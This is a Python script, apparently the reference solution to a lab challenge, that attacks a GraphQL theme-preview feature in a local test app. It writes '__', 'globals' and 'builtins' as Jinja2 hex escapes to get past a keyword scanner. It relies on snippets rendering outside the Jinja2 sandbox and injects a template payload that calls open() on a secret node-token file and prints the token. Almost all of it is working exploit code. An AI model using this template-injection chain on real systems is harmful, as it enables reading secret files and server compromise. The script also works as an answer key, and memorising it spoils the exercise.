#!/usr/bin/env python3
"""GQL-VH-04 Theme preview: snippets that skip the sandbox. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The report builder API's themePreview renders a help centre theme: a page layout and snippets, included with
{{ snippet("name") }}. A theme scanner refuses __, import, subclasses, globals and builtins (after Unicode
normalisation) in the layout and in every snippet. The layout renders in Jinja2's SandboxedEnvironment; the
snippet() helper renders snippets in a plain Environment. Jinja2 string literals decode hexadecimal escapes, so
'\\x5f\\x5f' is __ by the time Jinja2 looks it up, and the scanner never sees an underscore. The snippet travels
in a JSON variable, because GraphQL string literals do not accept that escape.
Python 3 standard library only. Exit status 0: the preview returned the node token; 1: a step was blocked (the
patched build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
BACKSLASH = chr(92)
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
PREVIEW = "query T($t: ThemeInput!) { themePreview(theme: $t) { name html } }"


def x(text: str) -> str:
    """Text written as Jinja2 hexadecimal escapes, one per character: backslash, x, two hex digits."""
    return "".join(BACKSLASH + "x%02x" % ord(c) for c in text)


# ''.__class__ and the builtins' open(), with every underscore and the refused words spelled as escapes
PROBE = "{{ ''['" + x("__") + "class" + x("__") + "'] }}"
READ = ("{{ (lipsum|attr('" + x("__") + x("g") + "lobals" + x("__") + "'))['" + x("__") + "buil" + x("t") + "ins"
        + x("__") + "']['open']('" + TOKEN_FILE + "').read() }}")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def preview(nf: NexaFlow, layout: str = "", snippets: dict[str, str] | None = None) -> Response:
    theme = {"name": "Spring refresh", "layout": layout,
             "snippets": [{"name": k, "body": v} for k, v in (snippets or {}).items()]}
    return nf.graphql(PREVIEW, {"t": theme})


def html_of(r: Response) -> str | None:
    doc = r.json() or {}
    return ((doc.get("data") or {}).get("themePreview") or {}).get("html")


def problem(r: Response) -> str:
    doc = r.json() or {}
    errors = doc.get("errors") or [{}]
    return f"{r.status} {errors[0].get('extensions', {}).get('code', '')}: {errors[0].get('message', r.text[:200])}"


def step1_theme(nf: NexaFlow) -> None:
    doc = nf.graphql('{ __type(name: "ThemeInput") { inputFields { name type { kind ofType { kind ofType { name } } } } }'
                     ' snippet: __type(name: "ThemeSnippetInput") { inputFields { name } } }').json() or {}
    theme = [f["name"] for f in doc["data"]["__type"]["inputFields"]]
    snippet = [f["name"] for f in doc["data"]["snippet"]["inputFields"]]
    print(f"[1] ThemeInput {theme}; ThemeSnippetInput {snippet}")
    r = preview(nf, snippets={"header": "<strong>{{ org.name }}</strong>", "footer": "{{ org.support_email }}"})
    if html_of(r) is None:
        raise Blocked(f"step 1: an ordinary theme preview failed ({problem(r)})")
    print(f"    default layout with a header and a footer snippet -> {re.sub(r'<[^>]+>', ' ', html_of(r))[:160]!r}")
    refused = preview(nf, snippets={"footer": "{{ ''.__class__ }}"})
    print(f"    {{{{ ''.__class__ }}}} in a snippet: {problem(refused)}")


def step2_which_part(nf: NexaFlow) -> None:
    in_layout = preview(nf, layout=f"<div>{PROBE}</div>")
    in_snippet = preview(nf, layout='<div>{{ snippet("probe") }}</div>', snippets={"probe": PROBE})
    print(f"[2] {PROBE} in the layout: {html_of(in_layout) if html_of(in_layout) is not None else problem(in_layout)}")
    out = html.unescape(html_of(in_snippet) or "")
    print(f"    the same in a snippet: {out if html_of(in_snippet) is not None else problem(in_snippet)}")
    if "<class 'str'>" not in out:
        raise Blocked(f"step 2: snippets are sandboxed too ({out or problem(in_snippet)})")


def step3_node_token(nf: NexaFlow) -> str:
    r = preview(nf, layout='<div>{{ snippet("footer") }}</div>', snippets={"footer": READ})
    out = html_of(r)
    print(f"[3] snippet {READ}\n    -> {out if out is not None else problem(r)}")
    token = TOKEN_RE.search(out or "")
    if not token:
        raise Blocked(f"step 3: the snippet did not return the node token ({out or problem(r)})")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_theme(nf)
    step2_which_part(nf)
    return step3_node_token(nf)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="aisha.khan")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the help centre service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
